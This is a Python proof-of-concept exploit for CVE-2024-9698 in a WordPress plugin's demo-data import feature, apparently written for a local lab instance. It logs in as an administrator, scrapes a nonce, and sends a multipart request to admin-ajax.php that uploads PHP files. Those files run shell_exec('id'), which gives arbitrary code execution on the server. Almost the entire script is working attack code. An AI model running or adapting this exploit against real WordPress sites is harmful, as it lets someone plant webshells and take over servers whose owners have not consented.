"""CVE-2024-9698: admin dengan cap import -> upload .php arbitrer via CT_CTDI_import_demo_data."""
import http.cookiejar, urllib.request, urllib.error, urllib.parse, re, sys, uuid

B = "http://127.0.0.1:8095"
NONCE = sys.argv[1] if len(sys.argv) > 1 else ""

class NR(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None

def req(op, url, data=None, raw=None, ctype=None):
    if raw is not None:
        r = urllib.request.Request(url, data=raw, headers={"User-Agent": "Mozilla/5.0", "Content-Type": ctype}, method="POST")
    elif data:
        r = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode(), headers={"User-Agent": "Mozilla/5.0"}, method="POST")
    else:
        r = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    try:
        rr = op.open(r, timeout=25); return rr.status, rr.headers.get("Location","") + " || " + rr.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), NR())
req(op, B + "/wp-login.php")
req(op, B + "/wp-login.php", {"log": "admin", "pwd": "adminpass", "wp-submit": "Log In", "redirect_to": B + "/wp-admin/", "testcookie": "1"})
print("logged-in", any(c.name.startswith("wordpress_logged_in") for c in cj))
stn, txtn = req(op, B + "/?_ctdinonce=1")
import re as _re
NONCE = _re.search(r"CTDINONCE=(\w+)", txtn).group(1)
print("nonce", NONCE)

marker = "0xfay" + uuid.uuid4().hex[:8]
payload = f"<?php echo '{marker}'; echo '|'; echo shell_exec('id'); ?>"
bnd = "----lab" + uuid.uuid4().hex
parts = []
def field(name, val):
    parts.append(f"--{bnd}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{val}\r\n".encode())
field("action", "CT_CTDI_import_demo_data")
field("security", NONCE)
field("selected", "0")
for fn in ("content_file", "widget_file", "customizer_file", "redux_file"):
    parts.append(f"--{bnd}\r\nContent-Disposition: form-data; name=\"{fn}\"; filename=\"x.php\"\r\nContent-Type: application/x-php\r\n\r\n".encode() + payload.encode() + b"\r\n")
parts.append(f"--{bnd}--\r\n".encode())
body = b"".join(parts)

st, txt = req(op, B + "/wp-admin/admin-ajax.php", raw=body, ctype=f"multipart/form-data; boundary={bnd}")
print("upload", st, len(txt))
print(txt[:300].replace("\n", " "))
